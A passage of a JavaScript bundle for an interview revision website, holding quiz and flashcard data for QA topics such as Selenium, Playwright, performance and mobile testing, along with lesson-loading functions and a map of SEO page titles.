it."},{"q":"A GraphQL answer has status 200. Where can errors be?","o":["Nowhere","In the errors field of the body","In the address","In the cookie"],"a":1,"e":"Check the body."}],"id":"api-testing","title":"API Testing","meta":"Status codes, Postman, REST Assured, mocks","lead":"Testing below the surface: what to check in an API, Postman collections, automated tests in Java and Python, access rights, contracts and mocks."},{"n":40,"secs":[{"k":"","id":"sl-core","h":"How Selenium works, and good locators","cards":[["Downloads the right driver automatically","Selenium Manager"],["Ends the whole session","<code>driver.quit()</code>"],["Button in the row of \"Asha\"","<code>//tr[td[normalize-space()='Asha']]//button</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sl-waits","h":"Waits: the reason most tests are flaky","cards":[["Waits for a condition at one place","Explicit wait (<code>WebDriverWait</code>)"],["Own interval and ignored exceptions","<code>FluentWait</code>"],["Something lies on top of the button","<code>ElementClickInterceptedException</code>"]],"viz":"slwait","iq":[0,0,0,0,0]},{"k":"","id":"sl-actions","h":"Frames, windows, alerts, uploads, shadow DOM","cards":[["Out of all frames","<code>switchTo().defaultContent()</code>"],["Into a shadow DOM","<code>getShadowRoot()</code>"],["Cancel an alert","<code>dismiss()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sl-testng","h":"TestNG and JUnit: structure, data, parallel","cards":[["Own variable for each thread","<code>ThreadLocal</code>"],["Reports all soft assertions","<code>assertAll()</code>"],["Reacts to failures, e.g. with a screenshot","<code>ITestListener</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sl-grid","h":"Grid, headless, BiDi and what's new","cards":[["Driver for a remote grid","<code>RemoteWebDriver</code>"],["Browser reports events by itself","WebDriver BiDi"],["Distributes sessions in Grid 4","Distributor"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"sl-trouble","h":"Selenium problems: what would you do?","cards":[["Tests that fail at random","Flaky tests"],["60 failures: first step","Group by error message"],["Rows are redrawn in a loop","Search for row i again each time"]],"iq":[0,0,0,0,0]}],"quiz":[{"q":"What translates Selenium's commands for the browser?","o":["TestNG","The driver, such as chromedriver","Maven","The Grid"],"a":1,"e":"In the W3C WebDriver protocol."},{"q":"What finds the right driver automatically?","o":["WebDriverWait","Selenium Manager","Page Factory","BiDi"],"a":1,"e":"Built in since 4.6."},{"q":"Which locator is usually the most stable?","o":["An absolute XPath","A CSS class for colour","data-testid","The third button"],"a":2,"e":"It exists only for tests."},{"q":"What does findElements return if nothing is found?","o":["null","An exception","An empty list","A false"],"a":2,"e":"Good for \"it isn't there\"."},{"q":"Which wait do you use by default?","o":["Thread.sleep","Implicit","Explicit","None"],"a":2,"e":"It waits for a certain condition."},{"q":"The page was redrawn and your element fails. Which exception?","o":["NoSuchWindow","StaleElementReference","InvalidSelector","Timeout"],"a":1,"e":"Search for it again."},{"q":"An element is visible but not found. What do you suspect?","o":["A cookie","An iframe","A slow disk","TestNG"],"a":1,"e":"Switch into the frame first."},{"q":"How do you upload a file?","o":["Click and control the system window","sendKeys with the path on the input","With alert","Not possible"],"a":1,"e":"No window needed."},{"q":"What's missing if an Actions chain does nothing?","o":["click()","perform()","quit()","get()"],"a":1,"e":"Without it, nothing is carried out."},{"q":"Parallel tests click in the same browser. What's the solution?","o":["A longer wait","A driver per thread with ThreadLocal","One more assertion","Implicit waits"],"a":1,"e":"Static drivers are shared."},{"q":"What must follow soft assertions?","o":["quit()","assertAll()","A retry","A screenshot"],"a":1,"e":"Otherwise failures are lost."},{"q":"What does WebDriver BiDi add?","o":["New locators","Events from the browser to the test","A test runner","Mobile devices"],"a":1,"e":"Over a WebSocket."},{"q":"A test is green locally and red in CI. What do you look at first?","o":["The salary","Screenshot and log of the failed run","The pom.xml","The weather"],"a":1,"e":"Then compare the environments."}],"id":"selenium","title":"Selenium","meta":"Locators, waits, TestNG, Grid","lead":"Selenium for interviews: how WebDriver works, stable locators, the right waits, frames and windows, TestNG, parallel runs on a Grid, and flaky tests."},{"n":41,"secs":[{"k":"","id":"pw-core","h":"Playwright basics: browser, context, page","cards":[["Like a fresh private window","Browser context"],["Watch tests step by step","<code>npx playwright test --ui</code>"],["Default time of expect","5 seconds"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pw-locators","h":"Locators like a user would describe them","cards":[["Field by its label","<code>getByLabel('Email')</code>"],["Fails if there's more than one hit","Strict mode"],["Records clicks as code","<code>npx playwright codegen</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pw-fixtures","h":"Fixtures, sign-in and configuration","cards":[["Save the session","<code>context().storageState({ path })</code>"],["Extend the test with your own fixtures","<code>test.extend</code>"],["Once for each worker process","<code>scope: 'worker'</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pw-network","h":"Network, API and time under control","cards":[["Answer a request yourself","<code>route.fulfill({ json })</code>"],["Let 25 minutes pass","<code>page.clock.fastForward('25:00')</code>"],["Simulate a lost connection","<code>route.abort()</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pw-ci","h":"Debugging, parallel runs and CI","cards":[["Every step, after the fact","Trace viewer"],["Repeat one test 50 times","<code>--repeat-each=50</code>"],["Combine reports of several shards","<code>merge-reports</code>"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pw-move","h":"Scenarios, and moving from Selenium","cards":[["Catch emails in the test environment","Mailpit"],["Does my test notice errors?","Break the feature on purpose"],["Runner with fixtures and projects exists for","JavaScript and TypeScript"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What does each Playwright test get by default?","o":["The same page","Its own browser context","Its own computer","A new database"],"a":1,"e":"So tests are isolated."},{"q":"Which assertion waits?","o":["expect(await x.isVisible()).toBe(true)","await expect(x).toBeVisible()","x.isVisible()","expect(x)"],"a":1,"e":"It tries again until the limit."},{"q":"Which locator is recommended first?","o":["CSS class","XPath","getByRole","nth"],"a":2,"e":"Like users and screen readers see it."},{"q":"A locator fits two buttons. What does click() do?","o":["Clicks the first","Clicks both","Fails because of strict mode","Waits forever"],"a":2,"e":"Make the locator more exact."},{"q":"Where do you start waitForEvent('popup')?","o":["Before the click, without await","After the click","In the config","Not at all"],"a":0,"e":"Otherwise you may miss it."},{"q":"How do you sign in once for 300 tests?","o":["With waitForTimeout","With storageState from a setup project","With retries","With sharding"],"a":1,"e":"Cookies are loaded at the start."},{"q":"When is the cleaning-up part of a fixture run?","o":["Before use","After use","Only after success","Never"],"a":1,"e":"Also after failures."},{"q":"How do you simulate a server error?","o":["Switch the server off","page.route with fulfill and status 500","page.reload","expect.soft"],"a":1,"e":"Set it before goto."},{"q":"How do you test a message that appears after 25 minutes?","o":["Wait 25 minutes","page.clock.fastForward","A retry","Not at all"],"a":1,"e":"The clock is under control."},{"q":"What do you open after a failure in CI?","o":["The source of Chromium","The trace","The config","A new ticket only"],"a":1,"e":"It shows each step."},{"q":"What does --shard=1/4 do?","o":["Runs a test four times","Runs a quarter of the tests on this machine","Uses four workers","Skips tests"],"a":1,"e":"The parts are merged later."},{"q":"A test passes only on the second try. How is it reported?","o":["Passed","Flaky","Failed","Skipped"],"a":1,"e":"Look at this list regularly."}],"id":"playwright","title":"Playwright","meta":"Locators, fixtures, network, traces","lead":"Playwright in depth: contexts and auto-waiting, locators like a user would describe them, fixtures, network mocks, traces, CI, and moving from Selenium."},{"n":42,"secs":[{"k":"","id":"fw-design","h":"Page objects and framework design","cards":[["Create test data with readable steps","Builder"],["Locators and actions of a page in one class","Page Object Model"],["Same test, many data sets","Data-driven"]],"viz":"fwlayers","iq":[0,0,0,0,0,0,0]},{"k":"","id":"fw-bdd","h":"BDD with Cucumber","cards":[["Same scenario for many lines","Scenario Outline with Examples"],["Choose scenarios","Tags"],["Share state between step classes","Dependency injection"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"fw-data","h":"Test data and environments","cards":[["Makes random data repeatable","Seed"],["Real database for each run","Testcontainers"],["Replace personal data","Masking"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"fw-java","h":"Java and Python for automation engineers","cards":[["Content of two strings in Java","<code>equals()</code>"],["Runs unit tests in Maven","Surefire"],["<code>WebDriver driver = new ChromeDriver()</code> shows","Polymorphism"]],"iq":[0,0,0,0,0,0,0]},{"k":"","id":"fw-strategy","h":"What to automate, and proving its value","cards":[["Mostly slow browser tests","Ice cream cone"],["Changes the code to test the tests","Mutation testing"],["Share of flaky tests to aim for","Under 1%"]],"iq":[0,0,0,0,0,0],"play":1}],"quiz":[{"q":"Where do assertions belong?","o":["In page objects","In the tests","In the driver","In the pom.xml"],"a":1,"e":"Pages return values."},{"q":"A locator changes. How many places do you edit with page objects?","o":["Every test","One","Two","None"],"a":1,"e":"That's the main advantage."},{"q":"Which pattern helps to create readable test data?","o":["Singleton","Builder","Observer","Proxy"],"a":1,"e":"For example anOrder().paid()."},{"q":"Why shouldn't the driver be a singleton?","o":["It's slow","Parallel tests would share one browser","Java forbids it","Reports break"],"a":1,"e":"Use one per thread."},{"q":"In Cucumber, what runs the same scenario for several lines?","o":["Background","Scenario Outline","Hook","Tag"],"a":1,"e":"With Examples."},{"q":"Which step is better?","o":["I click #btn-login","I sign in as a member","I type into field 2","I wait 3 seconds"],"a":1,"e":"It says what, not how."},{"q":"Two parallel tests change the same user. What's the best solution?","o":["Longer waits","Each creates its own user","Retries","Fewer tests"],"a":1,"e":"Independent data."},{"q":"May a copy of production with customer data be used for testing?","o":["Yes","Only masked or replaced","Only at night","Only for seniors"],"a":1,"e":"Personal data is protected."},{"q":"How do you compare strings in Java?","o":["==","equals()","=","is"],"a":1,"e":"== compares references."},{"q":"What do you automate first?","o":["The newest feature","Stable, important and frequent ways","Everything","Rare cases"],"a":1,"e":"There the benefit is greatest."},{"q":"30 combinations of a rule: where do you test them?","o":["In the browser","In unit tests","By hand","In production"],"a":1,"e":"The lowest level that can find the error."},{"q":"What does 100% code coverage prove?","o":["No bugs","Every line ran once","All requirements are met","Good assertions"],"a":1,"e":"Nothing about the checks."}],"id":"test-frameworks","title":"Test Automation Frameworks","meta":"Page objects, Cucumber, data, strategy","lead":"Explain your framework with confidence: layers and page objects, BDD with Cucumber, test data, the Java and Python that gets asked, and what to automate."},{"n":43,"secs":[{"k":"","id":"pf-basics","h":"Performance testing: terms and test types","cards":[["Pause between two clicks","Think time"],["Requests per second","Throughput"],["95% are faster than this","p95"]],"iq":[0,0,0,0,0,0],"play":1},{"k":"","id":"pf-jmeter","h":"JMeter: what you have to know","cards":[["Run JMeter without the window","<code>jmeter -n -t … -l …</code>"],["Own data for each user","CSV Data Set Config"],["Read a value from a JSON answer","JSON Extractor"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pf-k6","h":"k6, Gatling and tests in the pipeline","cards":[["Decides about pass or fail in k6","Threshold"],["Fixed requests per second","Arrival rate, open model"],["Performance tests in Python","Locust"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"pf-analyse","h":"Finding the bottleneck","cards":[["1 query for the list + 1 for each row","N+1 problem"],["Throughput flat, time rises","Saturation point, the knee"],["Find a leak","Soak test and two heap dumps"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"Which test looks for the limit?","o":["Load","Stress","Soak","Smoke"],"a":1,"e":"You go beyond the expected amount."},{"q":"Memory rises for hours. Which test shows it?","o":["Spike","Soak","Unit","Smoke"],"a":1,"e":"Normal load for a long time."},{"q":"p95 is 800 ms. What does it mean?","o":["The average is 800 ms","5% of requests are slower","95% take 800 ms","The slowest takes 800 ms"],"a":1,"e":"Percentiles show the tail."},{"q":"10 visits per second, each lasting 60 seconds. How many users at once?","o":["60","100","600","6,000"],"a":2,"e":"Little's law: 10 × 60."},{"q":"100 threads, ramp-up 50 s: how many start per second?","o":["1","2","5","100"],"a":1,"e":"100 divided by 50."},{"q":"In JMeter, every request after login gets 401. What's missing?","o":["A listener","Correlation of the token","Think time","A report"],"a":1,"e":"Read it and send it along."},{"q":"Why run JMeter without its window?","o":["Nicer reports","The window distorts the results","It's required","More protocols"],"a":1,"e":"It needs CPU and memory."},{"q":"What makes a k6 run fail?","o":["A check","A broken threshold","sleep","A group"],"a":1,"e":"Checks only count."},{"q":"Which model keeps sending the same rate when the server is slow?","o":["Closed","Open","Manual","Ramp-down"],"a":1,"e":"Like real visitors."},{"q":"CPU is low, answers are slow. What's happening?","o":["Nothing","Requests are waiting for something","Too little load","A fast network"],"a":1,"e":"Database, lock, pool or another service."},{"q":"One query for a list and one for each row. What is it called?","o":["Deadlock","N+1 problem","Race condition","Cache miss"],"a":1,"e":"Use a JOIN or IN."},{"q":"Throughput no longer rises, time does. What have you found?","o":["An error in the tool","The saturation point","The average","A leak"],"a":1,"e":"Something is full."}],"id":"performance-testing","title":"Performance Testing","meta":"Percentiles, JMeter, k6, bottlenecks","lead":"Performance testing for interviews: kinds of tests, percentiles and Little’s law, JMeter and k6, and how to find the bottleneck from the results."},{"n":44,"secs":[{"k":"","id":"mb-basics","h":"Testing mobile apps","cards":[["Test versions for iOS","TestFlight"],["Android logs","<code>adb logcat</code>"],["Publish to 1%, 10%, 50%","Staged rollout"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"mb-appium","h":"Appium, Espresso, XCUITest, Maestro","cards":[["Locator for both systems","Accessibility id"],["Switch to the web part of a hybrid app","<code>driver.context(\"WEBVIEW_…\")</code>"],["Simple app tests in YAML","Maestro"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"What's typical for mobile and rare on the desktop?","o":["Wrong passwords","Calls and lost signal in the middle of something","Long texts","Slow databases"],"a":1,"e":"Interruptions are part of everyday life."},{"q":"How do you choose test devices?","o":["The newest","By the usage data","By price","All"],"a":1,"e":"Plus one weak device."},{"q":"Which needs a real device?","o":["Reading text","Camera and real speed","Checking a label","Opening a page"],"a":1,"e":"Emulators use your computer's power."},{"q":"An update should be tested from…","o":["the last version only","several old versions","a new installation only","the web page"],"a":1,"e":"Users skip versions."},{"q":"A faulty feature is live in the app. What's the fastest way?","o":["A new version","Switch it off with a feature flag","An email","Waiting"],"a":1,"e":"No store check needed."},{"q":"Which protocol does Appium use?","o":["SOAP","WebDriver","FTP","GraphQL"],"a":1,"e":"The same as Selenium."},{"q":"Which locator is best for Android and iOS?","o":["XPath","Accessibility id","Coordinates","Colour"],"a":1,"e":"Fast and helpful for people too."},{"q":"Which tool is the fastest only for Android?","o":["Appium","Espresso","Postman","XCUITest"],"a":1,"e":"It runs inside the app."},{"q":"How do you reach a page deep in the app quickly?","o":["Reinstall","With a deep link","With a swipe","With XPath"],"a":1,"e":"It saves the long way."},{"q":"What does the system do with an app in the background?","o":["Nothing","It may close it to free memory","It updates it","It deletes it"],"a":1,"e":"Check that the entered data is still there."},{"q":"What does a simulator not show?","o":["Layout","Real speed and sensors","Texts","Navigation"],"a":1,"e":"Use real devices for these."},{"q":"How do you switch to the web part of a hybrid app?","o":["switchTo().frame","driver.context","getShadowRoot","A new driver"],"a":1,"e":"Back with NATIVE_APP."}],"id":"mobile-testing","title":"Mobile Testing","meta":"Interruptions, devices, Appium","lead":"Testing apps on real phones: interruptions, networks, updates and devices, and automation with Appium, Espresso, XCUITest and Maestro."},{"n":45,"secs":[{"k":"","id":"qr-cases","h":"Situations: release, conflict, escaped bugs","cards":[["Structure of a risk message","Facts, options, recommendation"],["After each escaped bug","A test at the lowest suitable level"],["Little time: test by","Risk"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"qr-coding","h":"Coding tasks for test engineers","cards":[["Missing number from 1 to n","n(n+1)/2 minus the sum"],["Find duplicates quickly","Set"],["Balanced brackets","Stack"]],"iq":[0,0,0,0,0],"play":1},{"k":"","id":"qr-strategy","h":"Design a test strategy","cards":[["Risk × ?","Likelihood × damage"],["Testing microservices without starting everything","Contract tests"],["Not testing AI answers word for word, but with","Criteria and sample questions"]],"iq":[0,0,0,0,0,0]},{"k":"","id":"qr-talk","h":"Your experience, and questions from HR","cards":[["Situation, task, action, result","STAR"],["Length of \"tell me about yourself\"","About 90 seconds"],["Better than a list of tools","A small project with code"]],"iq":[0,0,0,0,0,0]}],"quiz":[{"q":"A critical bug two hours before the release: first step?","o":["Stop everything","Confirm it and inform the product owner with options","Fix it","Say nothing"],"a":1,"e":"The decision needs facts."},{"q":"A bug slipped through to production. What follows after the fix?","o":["Find the guilty person","Find the gap and add a test","Nothing","Test everything again"],"a":1,"e":"Without blame."},{"q":"You have a fifth of the time for regression. How do you choose?","o":["Alphabetically","By risk","At random","The easiest"],"a":1,"e":"And say what's left out."},{"q":"You should mark a test as passed that you didn't run. What do you do?","o":["Do it","Refuse politely and offer \"not run\" with the risk","Quit","Delete the test"],"a":1,"e":"A false report harms everyone."},{"q":"Which structure checks whether brackets match?","o":["Queue","Stack","Set","Tree"],"a":1,"e":"The last opened is closed first."},{"q":"How do you find the missing number from 1 to n?","o":["Sort and guess","n(n+1)/2 minus the sum","A stack","Two pointers"],"a":1,"e":"In one pass."},{"q":"How do you compare two lists with duplicates?","o":["Two sets","Count in a map","Sort only one","By length"],"a":1,"e":"Sets lose the number."},{"q":"After writing code in an interview, what do you do?","o":["Wait","Test it aloud, with empty input too","Delete comments","Add a framework"],"a":1,"e":"You're a tester."},{"q":"A strategy interview begins with…","o":["tools","users, goals and risks","the team size","the budget"],"a":1,"e":"Everything follows from that."},{"q":"How do you test a chatbot's answers?","o":["Word for word","With criteria and sample questions","Not at all","With XPath"],"a":1,"e":"Texts differ each time."},{"q":"What's the longest part of a STAR answer?","o":["Situation","Action","Task","Result"],"a":1,"e":"What did you do?"},{"q":"What convinces more than a certificate when changing to automation?","o":["A long CV","A small public project with clean tests","A list of tools","A recommendation of a tool"],"a":1,"e":"Code can be looked at."}],"id":"qa-rounds","title":"QA Scenarios and Rounds","meta":"Situations, coding, strategy, stories","lead":"The rounds that decide: difficult situations, coding tasks for test engineers, designing a test strategy, and telling your own experience."}];

const DV={"html":"1c9a977603","css":"644886082b","js":"e0b2604e6f","browser":"14d2e92819","security":"4533ebeb39","storage":"4d098d97b8","caching":"9b98008d97","typescript":"cc928df423","react":"dd99d953ae","nextjs":"2ccb4fb547","angular":"6a6316a362","vue":"b1e729f17a","testing":"bd24d880ed","tooling":"6f08e47369","sysdesign":"4ba1a154ac","rounds":"c793a52cbb","scenarios":"1189e53106","nodejs":"69bb75fcb3","express":"4f3437af23","nestjs":"fe4e087b9e","python":"954bb447d0","django":"8b3d5e3bc0","fastapi":"66bf4e9db0","flask":"ad782fb27a","linux":"64e5c3a41e","git":"445e6ca767","docker":"7e40c52bce","cicd":"7543caf168","kubernetes":"59e22d95b5","aws":"91299a26e4","azure":"67faf4d96d","terraform":"deb6bbbcfc","ansible":"795b2d356f","monitoring":"fd17b64894","devsecops":"ee350f53e9","devops-rounds":"6391c3a637","manual-testing":"53818f967b","sql-testing":"e4ce6bcf14","api-testing":"7f389dbcf0","selenium":"d9b6a6907e","playwright":"a14616c512","test-frameworks":"1acf13997a","performance-testing":"5166813a18","mobile-testing":"2ba485260e","qa-rounds":"091ffedc97"};const __got={},__wait={};
function __load(id){if(__got[id])return Promise.resolve();if(__wait[id])return __wait[id];
  const base=PATHMODE?BASE:'';
  return __wait[id]=fetch(base+'data/'+id+'.json?v='+DV[id]).then(r=>{if(!r.ok)throw new Error('HTTP '+r.status);return r.json();}).then(d=>{const m=M.find(x=>x.id===id);m.secs.forEach(s=>Object.assign(s,d[s.id]||{}));__got[id]=1;SIDX=null;}).catch(e=>{delete __wait[id];throw e;});}
function __haveAll(){return M.every(m=>__got[m.id]);}
function __loadAll(){return Promise.all(M.map(m=>__load(m.id)));}
function __need(h){const m=M.find(x=>x.id===h||'quiz-'+x.id===h||'cards-'+x.id===h||'questions-'+x.id===h||x.secs.some(y=>y.id===h));return m?[m.id]:[];}
let __failed=false;
function __fail(e){console.error(e);if(__failed)return;__failed=true;const n=document.createElement('p');n.className='viz-s';n.setAttribute('role','alert');n.style.cssText='position:fixed;left:12px;right:12px;bottom:12px;z-index:99;background:var(--bg,#fff);padding:10px 14px;border:1px solid currentColor;border-radius:8px;margin:0';n.textContent='Some lesson content could not load. Check your connection and reload the page.';document.body.appendChild(n);}
const PV='2d0372a712';let __gotP=false,__waitP=null;
function __loadP(){if(__gotP)return Promise.resolve();return __waitP||(__waitP=fetch((PATHMODE?BASE:'')+'data/practice.json?v='+PV).then(r=>{if(!r.ok)throw new Error('HTTP '+r.status);return r.json();}).then(d=>{PROBS.forEach(p=>Object.assign(p,d[p.id]||{}));__gotP=true;}).catch(e=>{__waitP=null;throw e;}));}
function __ready(h){if(/^practice-/.test(h)&&!__gotP){__loadP().then(()=>route(),__fail);return false;}const need=__need(h).filter(id=>!__got[id]);if(!need.length)return true;Promise.all(need.map(__load)).then(()=>route(),__fail);return false;}
let __d3p=null;
function __d3(){if(window.d3)return Promise.resolve();return __d3p||(__d3p=new Promise((ok,no)=>{const s=document.createElement('script');s.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js';s.onload=ok;s.onerror=()=>{__d3p=null;no(new Error('d3 failed to load'));};document.head.appendChild(s);}));}

// Search titles: what each page is called in Google results and the browser tab.
// Keep each under about 60 characters and lead with the words people search for.
// A page missing here falls back to "<lesson title>: <module> interview questions".
// Module overview pages target "<topic> revision notes"; the questions page is the one that targets "<topic> interview questions",
// so the two don't compete for the same search. QN gives the topic name searchers use where the module title differs.
const QN={browser:'Browser Internals',security:'Web Security',storage:'Browser Storage',caching:'Web Caching',testing:'Frontend Testing',tooling:'Git, npm and Tooling',rounds:'Coding and Behavioural',scenarios:'Scenario-Based Frontend'};
const qName=m=>QN[m.id]||m.title;
const qTitle=(m,n)=>{const t=`${n} ${qName(m)} Interview Questions and Answers`;return t.length>60?`${n} ${qName(m)} Interview Questions`:t};
const SEO={
home:'Interview Revision: Frontend, Backend, DevOps and Testing',
html:'HTML Revision Notes for Frontend Interviews',
css:'CSS Revision Notes for Frontend Interviews',
js:'JavaScript Revision Notes: Visual Lessons for Interviews',
browser:'How Browsers Work: Revision Notes for Frontend Interviews',
security:'Web Security Revision Notes for Frontend Developers',
storage:'Browser Storage Revision Notes for Frontend Interviews',
caching:'Web Caching Revision Notes for Frontend Interviews',
react:'React Revision Notes: Visual Lessons for Interviews',
nextjs:'Next.js Revision Notes: App Router Lessons for Interviews',
nodejs:"Node.js Revision Notes: Event Loop, APIs and Scaling",
python:"Python Revision Notes for Backend Interviews",
"nd-arch":"How Node.js Works: Single Thread, libuv, Thread Pool",
"nd-loop":"Node.js Event Loop: nextTick vs setImmediate",
"nd-modules":"CommonJS vs ES Modules, npm and TypeScript in Node.js",
"nd-async":"Node.js Async Patterns, Error Handling, EventEmitter",
"nd-streams":"Node.js Streams, Buffers and Backpressure Explained",
"nd-scale":"Node.js Worker Threads vs Cluster vs Child Process",
"nd-express":"Express Middleware, Fastify vs Express vs NestJS",
"nd-rest":"REST API Design Interview Questions: PUT vs PATCH",
"nd-auth":"Session vs JWT: Node.js Authentication Explained",
"nd-db":"N+1 Queries, Connection Pools and Transactions",
"nd-cache":"API Caching, Job Queues and Rate Limiting in Node.js",
"nd-security":"Node.js API Security: SSRF, Injection, Path Traversal",
"nd-testing":"Testing Node.js APIs: node:test, Integration, Mocks",
"nd-prod":"Node.js in Production: Graceful Shutdown, Memory Leaks",
"nd-output":"Node.js Output Questions: Event Loop Order and More",
"nd-machine":"Node.js Coding Round: LRU Cache, Retry, EventEmitter",
"py-basics":"Python Mutable vs Immutable, is vs == and Copies",
"py-collections":"Python List vs Tuple vs Set vs Dict, Comprehensions",
"py-functions":"Python *args, **kwargs, LEGB Scope and Closures",
"py-oop":"Python OOP: MRO, Dunder Methods and Dataclasses",
"py-decorators":"Python Decorators Explained with Examples",
"py-iter":"Python Generators vs Iterators: yield Explained",
"py-errors":"Python Exceptions and Context Managers (with)",
"py-typing":"Python Type Hints, Protocol and Pydantic Explained",
"py-memory":"Python Memory Management, Bytecode and Performance",
"py-gil":"Python GIL Explained: Threads vs Processes vs asyncio",
"py-async":"Python asyncio: Tasks, gather vs TaskGroup, Blocking",
"py-web":"FastAPI vs Django vs Flask: Interview Questions",
"py-db":"select_related vs prefetch_related, SQLAlchemy, N+1",
"py-testing":"pytest Interview Questions: Fixtures, Mock, Patch",
"py-prod":"Python in Production: Celery, Gunicorn, Packaging",
"py-output":"Python Output Questions with Answers Explained",
"py-machine":"Python Coding Round: Patterns and Problems",
"express":"Express.js and Fastify Interview Revision Notes",
"nestjs":"NestJS Interview Revision Notes (NestJS 12)",
"django":"Django and DRF Interview Revision Notes",
"fastapi":"FastAPI Interview Revision Notes",
"flask":"Flask Interview Revision Notes",
"ex-app":"Express 5 Routing: req.params vs req.query vs req.body",
"ex-middleware":"Express Middleware: Write Your Own, next() Explained",
"ex-errors":"Express Error Handling and Validation with Zod",
"ex-security":"Secure an Express App: Helmet, CORS, Cookies, Limits",
"ex-structure":"Express Project Structure and Testing with Supertest",
"fs-core":"Fastify vs Express: Schemas, Hooks and Plugins",
"ex-output":"Express Output Questions: What Does This Server Answer?",
"ns-modules":"NestJS Modules, Controllers and Providers Explained",
"ns-di":"NestJS Dependency Injection, Scopes, Custom Providers",
"ns-pipeline":"NestJS Request Lifecycle: Guards, Pipes, Interceptors",
"ns-validation":"NestJS Validation: ValidationPipe, DTOs and Zod",
"ns-auth":"NestJS Guards: JWT Authentication and Roles",
"ns-interceptors":"NestJS Interceptors vs Exception Filters",
"ns-data":"NestJS Config, Databases, forRoot vs forRootAsync",
"ns-micro":"NestJS Microservices, Queues and Events Explained",
"ns-testing":"Testing NestJS: Unit, e2e and overrideProvider",
"dj-request":"Django Request Response Cycle and MTV Explained",
"dj-models":"Django Models: on_delete, null vs blank, Migrations",
"dj-orm":"Django ORM Interview Questions: F, Q, N+1, QuerySets",
"dj-views":"Django Function vs Class-Based Views, Forms, Templates",
"dj-auth":"Django Custom User Model, Permissions and Security",
"dj-drf":"DRF Serializers and ViewSets Interview Questions",
"dj-drfauth":"DRF Permissions, Authentication and Pagination",
"dj-signals":"Django Signals, Caching, Async Views and Tasks",
"dj-testing":"Testing Django: TestCase, Admin and Settings",
"fa-params":"FastAPI Parameters, Request Body and Response Model",
"fa-pydantic":"Pydantic v2 Interview Questions: Validators, Settings",
"fa-depends":"FastAPI Depends: Dependency Injection Explained",
"fa-async":"FastAPI def vs async def, Lifespan, BackgroundTasks",
"fa-auth":"FastAPI JWT Authentication with OAuth2 Explained",
"fa-db":"FastAPI with SQLAlchemy: Async Sessions and N+1",
"fa-structure":"FastAPI Project Structure, Errors and Testing",
"fl-app":"Flask Application Factory and Blueprints Explained",
"fl-context":"Flask Application Context vs Request Context",
"fl-db":"Flask Sessions, SQLAlchemy, Login and CSRF",
"fl-testing":"Flask Error Handling, Testing and Deployment",
"linux":"Linux and Networking Interview Revision Notes",
"docker":"Docker Interview Revision Notes",
"kubernetes":"Kubernetes Interview Revision Notes",
"cicd":"CI/CD Interview Revision Notes: Actions, Jenkins",
"aws":"AWS Interview Revision Notes for DevOps",
"terraform":"Terraform Interview Revision Notes",
"monitoring":"Monitoring and SRE Interview Revision Notes",
"lx-files":"Linux File Permissions: chmod 755, chown, Links",
"lx-proc":"Linux Processes, Signals (SIGTERM vs SIGKILL), systemd",
"lx-bash":"Bash Scripting for Interviews: set -euo pipefail, awk",
"lx-net":"Networking for DevOps: TCP vs UDP, CIDR, DNS, L4 vs L7",
"lx-web":"Reverse Proxy, Nginx and TLS: 502 vs 504 Explained",
"lx-trouble":"Linux Server Slow? Troubleshooting Interview Questions",
"dk-what":"Docker Container vs VM: Namespaces, Cgroups, Images",
"dk-file":"Dockerfile Best Practices: Cache, CMD vs ENTRYPOINT",
"dk-run":"Docker Networks, Volumes and Port Mapping Explained",
"dk-compose":"Docker Compose: depends_on, Health Checks, Profiles",
"dk-secure":"Docker Image Security: Distroless, Non-Root, SBOM",
"dk-trouble":"Docker Exit Code 137 and Other Troubleshooting Questions",
"k8-arch":"Kubernetes Architecture: What Happens on kubectl apply",
"k8-work":"Kubernetes Deployment vs StatefulSet vs DaemonSet",
"k8-net":"Kubernetes Services, Ingress vs Gateway API, Policies",
"k8-config":"Kubernetes ConfigMap vs Secret, PV vs PVC Explained",
"k8-health":"Kubernetes Liveness vs Readiness, Requests vs Limits",
"k8-scale":"Kubernetes HPA vs VPA, Taints, Affinity, Autoscaling",
"k8-secure":"Kubernetes RBAC and Pod Security Interview Questions",
"k8-helm":"Helm vs Kustomize and GitOps with Argo CD Explained",
"k8-trouble":"Kubernetes Troubleshooting: CrashLoopBackOff, Pending",
"ci-pipeline":"CI/CD Pipeline Explained: Stages, DORA, Best Practices",
"ci-actions":"GitHub Actions Interview Questions: Jobs, Matrix, OIDC",
"ci-jenkins":"Jenkins Interview Questions: Jenkinsfile, Agents",
"ci-deploy":"Blue-Green vs Canary vs Rolling Deployment Explained",
"ci-secure":"CI/CD Security: Pin Actions, Secrets, Supply Chain",
"aw-iam":"AWS IAM Roles vs Users, Policies and Evaluation",
"aw-vpc":"AWS VPC: Public vs Private Subnet, Security Group vs NACL",
"aw-compute":"AWS EC2 vs ECS vs EKS vs Lambda: When to Use Which",
"aw-storage":"AWS S3 vs EBS vs EFS, Storage Classes, Presigned URLs",
"aw-data":"AWS SQS vs SNS, RDS vs DynamoDB, Multi-AZ vs Replica",
"aw-design":"AWS High Availability Design, RPO vs RTO and Cost",
"tf-core":"Terraform Plan and Apply, Resource vs Data Explained",
"tf-state":"Terraform State, S3 Locking, import and moved Blocks",
"tf-lang":"Terraform count vs for_each and lifecycle Explained",
"tf-modules":"Terraform Modules and Environments: Workspaces or Folders",
"tf-team":"Terraform in CI/CD, Drift and Terraform vs Ansible",
"mo-basics":"Metrics vs Logs vs Traces, Golden Signals, p99",
